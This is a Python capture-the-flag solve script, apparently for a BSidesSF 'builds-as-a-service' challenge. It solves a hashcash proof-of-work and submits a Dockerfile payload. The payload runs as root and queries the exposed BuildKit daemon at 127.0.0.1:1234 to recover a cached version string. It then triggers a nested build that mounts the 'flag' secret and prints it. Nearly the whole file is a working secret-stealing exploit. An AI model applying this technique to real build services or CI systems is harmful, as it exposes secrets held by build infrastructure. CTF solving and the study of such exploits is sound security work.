#!/usr/bin/env python3
import pexpect
import subprocess
import re
import sys

HOST = "builds-as-a-service-657418c1.challenges.bsidessf.net"
PORT = 4445

PAYLOAD = """FROM moby/buildkit:v0.17.1-rootless
USER root
RUN set -ex; \\
    buildctl --addr tcp://127.0.0.1:1234 du -v > /tmp/du.txt; \\
    VER=$(grep -oE 'echo [0-9a-f]+ > /tmp/version' /tmp/du.txt | awk '{print $2}' | head -n 1); \\
    echo "Found VER: $VER"; \\
    if [ -z "$VER" ]; then echo "Failed to find VER"; exit 1; fi; \\
    echo "FROM alpine:3.23.3" > /tmp/Dockerfile; \\
    echo "RUN echo $VER > /tmp/version" >> /tmp/Dockerfile; \\
    echo "RUN --mount=type=secret,id=flag cp /run/secrets/flag /flag.txt" >> /tmp/Dockerfile; \\
    echo "RUN cat /flag.txt" >> /tmp/Dockerfile; \\
    echo "dummy" > /tmp/dummy; \\
    echo "=== Triggering nested build ==="; \\
    buildctl --addr tcp://127.0.0.1:1234 build --frontend dockerfile.v0 --local context=/tmp --local dockerfile=/tmp --secret id=flag,src=/tmp/dummy --progress=plain > /tmp/out 2>&1 || true; \\
    echo "=== Nested build output ==="; \\
    cat /tmp/out; \\
    exit 1
"""

def main():
    print(f"[*] Connecting to {HOST}:{PORT}...")
    child = pexpect.spawn(
        f"socat STDIO,raw,echo=0 TCP:{HOST}:{PORT}",
        encoding="utf-8",
        timeout=120,
    )
    child.logfile = sys.stdout  # in mọi output ra terminal

    # Đọc challenge
    child.expect(r"Run: hashcash -mb(\d+) \"(.+?)\"")
    bits = child.match.group(1)
    resource = child.match.group(2)
    print(f"\n[*] PoW challenge: bits={bits}, resource={resource}")

    # Giải hashcash tự động
    print(f"[*] Solving hashcash ...")
    result = subprocess.run(
        ["hashcash", f"-mb{bits}", resource],
        capture_output=True, text=True
    )
    # hashcash in ra dạng "hashcash stamp: 1:28:..."
    stamp = result.stdout.strip()
    if "stamp:" in stamp:
        token = stamp.split("stamp:")[-1].strip()
    else:
        token = stamp
    print(f"[*] Token: {token}")

    # Gửi token
    child.expect("Enter your token:")
    child.sendline(token)

    # Chờ server sẵn sàng
    child.expect(r"\[\*\] Environment ready", timeout=60)
    print("\n[*] Environment ready, sending payload Dockerfile...")

    # Chờ prompt nhập Dockerfile
    child.expect("Paste your Dockerfile")

    # Gửi Dockerfile rồi Ctrl-D (EOF)
    child.send(PAYLOAD)
    child.sendcontrol('d')

    # Đọc output build cho đến khi kết thúc
    print("\n[*] Build output:")
    try:
        child.expect(pexpect.EOF, timeout=120)
    except pexpect.TIMEOUT:
        print("\n[!] Timeout waiting for build")

    # Tìm flag trong toàn bộ output
    output = child.before or ""
    flags = re.findall(r"CTF\{[^}]+\}", output)
    if flags:
        print(f"\n[+] FLAG FOUND: {flags[0]}")
    else:
        print("\n[-] Flag not found in output, check above manually")

if __name__ == "__main__":
    main()